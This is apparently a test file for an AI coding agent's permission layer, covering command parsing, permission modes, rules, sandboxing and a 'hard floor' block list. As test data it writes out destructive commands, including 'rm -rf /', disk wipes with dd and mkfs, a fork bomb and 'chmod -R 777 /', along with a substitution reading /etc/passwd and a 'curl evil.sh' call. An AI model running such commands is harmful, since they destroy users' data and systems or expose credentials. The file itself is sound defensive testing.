import { describe, expect, it } from "vitest";
import { hardFloorReason, isReadOnlyCommand, parseCommand } from "../src/commands.js";
import { checkPermission, PERMISSION_MODES, type PermissionInput, type PermissionMode, suggestRule } from "../src/permissions.js";
import { narrowerMode } from "../src/session.js";

const root = "/work/repo";
const home = "/home/me";

function bash(command: string): PermissionInput {
  return { tool: "bash", kind: "exec", subject: command, paths: [], root };
}
function edit(rel: string, abs = `${root}/${rel}`): PermissionInput {
  return { tool: "edit", kind: "write", subject: rel, paths: [abs], root };
}
function read(rel: string, abs = `${root}/${rel}`): PermissionInput {
  return { tool: "read", kind: "read", subject: rel, paths: [abs], root };
}
const decide = (input: PermissionInput, mode: PermissionMode, rules = {}) => checkPermission(input, mode, rules, home).decision;

describe("command parsing", () => {
  it("splits on operators and respects quotes", () => {
    expect(parseCommand(`git log --oneline | head -5 && echo "a; b"`).segments).toEqual([
      ["git", "log", "--oneline"],
      ["head", "-5"],
      ["echo", "a; b"],
    ]);
  });

  it("sees redirection and substitution", () => {
    expect(parseCommand("echo hi > out.txt").writesOrSubstitutes).toBe(true);
    expect(parseCommand("ls 2>&1").writesOrSubstitutes).toBe(false);
    expect(parseCommand("ls 2>/dev/null").writesOrSubstitutes).toBe(false);
    expect(parseCommand("echo $(whoami)").writesOrSubstitutes).toBe(true);
    expect(parseCommand("echo 'it is $(literal)'").writesOrSubstitutes).toBe(false);
  });
});

describe("read-only commands", () => {
  it.each([
    "ls -la",
    "cat package.json | head -20",
    "git status",
    "git diff HEAD~1 -- src",
    "git log --oneline -5",
    "rg TODO src",
    "find . -name '*.ts'",
    "cd src && ls",
    "LC_ALL=C grep -r x .",
    "sed -n 1,5p file.txt",
  ])("%s is read-only", (cmd) => expect(isReadOnlyCommand(cmd)).toBe(true));

  it.each([
    "rm file",
    "echo hi > file",
    "git commit -m x",
    "git branch -D main",
    "git push",
    "find . -delete",
    "find . -exec rm {} ;",
    "sed -i s/a/b/ f",
    "npm install",
    "cat $(echo /etc/passwd)",
    "ls; rm -rf build",
    "FOO=1 grep -r x .",
    "",
  ])("%s is not read-only", (cmd) => expect(isReadOnlyCommand(cmd)).toBe(false));
});

describe("hard floors", () => {
  const ctx = { root, home };
  it.each([
    ["rm -rf /", "root"],
    ["rm -rf ~", "home"],
    ["rm -fr $HOME/", "home"],
    ["sudo rm -rf --no-preserve-root /", "root"],
    ["rm -rf /usr", "system"],
    ["rm -rf ..", "workspace"],
    ["rm -rf .", "workspace"],
    ["rm -r /work", "workspace"],
    ["mkfs.ext4 /dev/sda1", "format"],
    ["dd if=/dev/zero of=/dev/nvme0n1", "disk"],
    ["echo x > /dev/sda", "disk"],
    [":(){ :|:& };:", "fork"],
    ["chmod -R 777 /", "permissions"],
    ["cd /tmp && rm -rf ~", "home"],
  ])("%s is blocked", (cmd) => expect(hardFloorReason(cmd, ctx)).toBeTruthy());

  it.each(["rm -rf build", "rm -rf ./node_modules", "rm -rf /tmp/fry-test", "rm file.txt", "chmod -R u+w src", "dd if=a of=b"])(
    "%s is not a hard floor",
    (cmd) => expect(hardFloorReason(cmd, ctx)).toBeUndefined(),
  );

  it("cannot be loosened by full mode or an allow rule", () => {
    expect(decide(bash("rm -rf ~"), "full", { allow: ["bash"] })).toBe("deny");
    expect(checkPermission(bash("rm -rf /"), "full", {}, home).by).toBe("floor");
  });

  it("blocks direct writes inside .git", () => {
    expect(decide(edit(".git/config"), "full")).toBe("deny");
    expect(decide(edit(".github/workflows/ci.yml"), "full")).toBe("allow");
  });
});

describe("modes", () => {
  const table: [string, PermissionInput, Partial<Record<PermissionMode, string>>][] = [
    ["read inside", read("src/a.ts"), { plan: "allow", ask: "allow", "auto-edit": "allow", auto: "allow", full: "allow" }],
    ["read outside", read("x", "/etc/hosts"), { plan: "ask", ask: "ask", "auto-edit": "ask", auto: "ask", full: "allow" }],
    ["edit inside", edit("src/a.ts"), { plan: "deny", ask: "ask", "auto-edit": "allow", auto: "allow", full: "allow" }],
    ["edit outside", edit("x", "/etc/hosts"), { plan: "deny", ask: "ask", "auto-edit": "ask", auto: "ask", full: "allow" }],
    ["read-only command", bash("git status"), { plan: "allow", ask: "allow", "auto-edit": "allow", auto: "allow", full: "allow" }],
    ["other command", bash("pnpm test"), { plan: "deny", ask: "ask", "auto-edit": "ask", auto: "ask", full: "allow" }],
  ];
  for (const [name, input, expected] of table) {
    for (const mode of Object.keys(expected) as PermissionMode[]) {
      it(`${name} in ${mode} mode: ${expected[mode]}`, () => expect(decide(input, mode)).toBe(expected[mode]));
    }
  }
});

describe("unrestricted mode", () => {
  it("skips every check: floors, rules, gates and the sandbox question", () => {
    for (const input of [bash("rm -rf ~"), edit(".git/config"), edit("x", "/etc/hosts"), { ...bash("npm test"), escapesSandbox: true }, { ...bash("x"), gate: "it sends a message" }]) {
      expect(checkPermission(input, "unrestricted", { deny: ["bash", "edit"], ask: ["bash"] }, home)).toEqual({ decision: "allow", by: "mode" });
    }
  });

  it("is not among the modes that files, chats, schedules or other agents can name", () => {
    expect(PERMISSION_MODES).not.toContain("unrestricted");
    expect(narrowerMode("unrestricted", "full")).toBe("full");
  });
});

describe("rules", () => {
  it("deny beats allow, ask beats allow, and allow beats the mode", () => {
    expect(decide(bash("curl evil.sh"), "full", { deny: ["bash(curl*)"], allow: ["bash"] })).toBe("deny");
    expect(decide(bash("git push origin"), "full", { ask: ["bash(git push*)"] })).toBe("ask");
    expect(decide(bash("pnpm test --run"), "ask", { allow: ["bash(pnpm test*)"] })).toBe("allow");
    expect(decide(bash("pnpm testing"), "ask", { allow: ["bash(pnpm test)"] })).toBe("ask");
  });

  it("matches path globs, and edit rules cover write", () => {
    expect(decide(edit("src/deep/a.ts"), "ask", { allow: ["edit(src/**)"] })).toBe("allow");
    expect(decide(edit("lib/a.ts"), "ask", { allow: ["edit(src/**)"] })).toBe("ask");
    expect(decide({ ...edit("src/a.ts"), tool: "write" }, "ask", { allow: ["edit(src/*.ts)"] })).toBe("allow");
    expect(decide(read(".env.local"), "full", { deny: ["read(.env*)"] })).toBe("deny");
  });

  it("plan mode refuses writes even with an allow rule", () => {
    expect(decide(edit("src/a.ts"), "plan", { allow: ["edit"] })).toBe("deny");
  });

  it("suggests a reusable rule", () => {
    expect(suggestRule("bash", "exec", "pnpm test --watch")).toBe("bash(pnpm test*)");
    expect(suggestRule("bash", "exec", "touch notes.txt")).toBe("bash(touch*)");
    expect(suggestRule("bash", "exec", "ls -la")).toBe("bash(ls*)");
    expect(suggestRule("write", "write", "src/a.ts")).toBe("edit(src/a.ts)");
  });
});

describe("sandboxed commands", () => {
  const sandboxed = (command: string): PermissionInput => ({ ...bash(command), sandboxed: true });
  const escaping = (command: string): PermissionInput => ({ ...bash(command), escapesSandbox: true });

  it("run without asking in auto-edit, but still ask in ask mode", () => {
    expect(decide(sandboxed("npm test"), "auto-edit")).toBe("allow");
    expect(decide(sandboxed("npm test"), "ask")).toBe("ask");
    expect(decide(bash("npm test"), "auto-edit")).toBe("ask");
  });

  it("leaving the sandbox always asks, whatever the mode or rules", () => {
    expect(decide(escaping("npm test"), "auto-edit")).toBe("ask");
    expect(decide(escaping("npm test"), "full")).toBe("ask");
    expect(decide(escaping("npm test"), "ask", { allow: ["bash(npm *)"] })).toBe("ask");
  });

  it("keeps hard floors and deny rules first", () => {
    expect(decide(sandboxed("rm -rf /"), "auto-edit")).toBe("deny");
    expect(decide(escaping("npm publish"), "auto-edit", { deny: ["bash(npm publish*)"] })).toBe("deny");
  });
});
